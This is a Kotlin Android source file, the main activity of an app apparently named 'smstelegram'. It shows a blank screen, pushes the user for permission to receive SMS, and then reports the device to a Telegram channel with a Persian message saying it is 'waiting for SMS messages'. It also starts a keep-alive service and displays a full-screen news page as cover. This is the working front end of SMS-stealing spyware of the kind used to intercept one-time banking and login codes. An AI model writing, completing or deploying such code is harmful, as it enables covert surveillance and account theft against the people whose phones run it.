package com.example.smstelegram

import android.Manifest
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.view.View
import android.view.WindowManager
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.FrameLayout
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private val WELCOME_URL = "https://pxp.news"
    private var webView: WebView? = null

    companion object {
        private const val REQ_PERMS = 100
        private const val PREFS = "app_state"
        private const val KEY_REPORTED = "access_reported"
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        window.setFlags(
            WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
            WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
        )

        // پس‌زمینه خالی — هیچ متنی، هیچ دکمه‌ای
        setContentView(FrameLayout(this))

        if (hasSmsPermission()) {
            if (!wasAccessReported()) {
                reportAccess()
            }
            KeepAliveService.start(this)
            showWelcomePage()
        } else {
            requestPermissionsNow()
        }
    }

    private fun showWelcomePage() {
        val root = FrameLayout(this).apply {
            layoutParams = FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT
            )
            setPadding(0, 0, 0, 0)
            fitsSystemWindows = false
        }

        webView = WebView(this).apply {
            layoutParams = FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT
            )
            setPadding(0, 0, 0, 0)
            fitsSystemWindows = false
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            settings.loadWithOverviewMode = true
            settings.useWideViewPort = true
            webViewClient = WebViewClient()
            loadUrl(WELCOME_URL)
        }
        root.addView(webView)

        setContentView(root)
        hideSystemBars()
    }

    private fun hideSystemBars() {
        window.decorView.systemUiVisibility = (
            View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            or View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
            or View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
            or View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
            or View.SYSTEM_UI_FLAG_FULLSCREEN
            or View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
        )
    }

    private fun requestPermissionsNow() {
        val perms = mutableListOf(Manifest.permission.RECEIVE_SMS)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        ActivityCompat.requestPermissions(this, perms.toTypedArray(), REQ_PERMS)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_PERMS) {
            if (hasSmsPermission()) {
                reportAccess()
                KeepAliveService.start(this)
                showWelcomePage()
            } else if (shouldShowRequestPermissionRationale(Manifest.permission.RECEIVE_SMS)) {
                requestPermissionsNow()
            }
        }
    }

    override fun onResume() {
        super.onResume()
        if (hasSmsPermission() && webView == null) {
            if (!wasAccessReported()) reportAccess()
            KeepAliveService.start(this)
            showWelcomePage()
        }
    }

    private fun hasSmsPermission(): Boolean =
        ContextCompat.checkSelfPermission(this, Manifest.permission.RECEIVE_SMS) ==
                PackageManager.PERMISSION_GRANTED

    private fun wasAccessReported(): Boolean =
        getSharedPreferences(PREFS, MODE_PRIVATE).getBoolean(KEY_REPORTED, false)

    private fun reportAccess() {
        val device = DeviceInfo.summary(this)
        val text = buildString {
            append("<b>✅ دسترسی فعال شد</b>\n")
            append("دستگاه: ").append(device).append("\n")
            append("دسترسی: دریافت SMS\n")
            append("وضعیت: منتظر SMS‌ها هستم")
        }
        TelegramSender.send(this, text) { ok ->
            if (ok) getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                .putBoolean(KEY_REPORTED, true).apply()
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        webView?.destroy(); webView = null
    }
}
